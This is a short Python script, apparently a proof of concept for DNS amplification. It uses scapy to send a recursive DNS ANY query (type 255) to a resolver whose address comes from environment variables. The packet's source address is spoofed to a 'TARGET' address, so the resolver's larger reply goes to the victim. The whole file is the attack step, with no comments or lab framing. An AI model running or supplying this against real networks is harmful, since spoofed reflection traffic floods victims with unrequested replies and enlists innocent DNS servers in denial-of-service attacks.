import os
from dotenv import load_dotenv
from scapy.all import *

load_dotenv()

target=os.getenv("TARGET")
dns1=os.getenv("DNS1")
qname=os.getenv("QNAME")

ip = IP(src=target, dst=dns1)

udp = UDP(dport=53)

dns = DNS(rd=1, qdcount=1, qd=DNSQR(qname=qname, qtype=255))

request = (ip/udp/dns)

send(request)
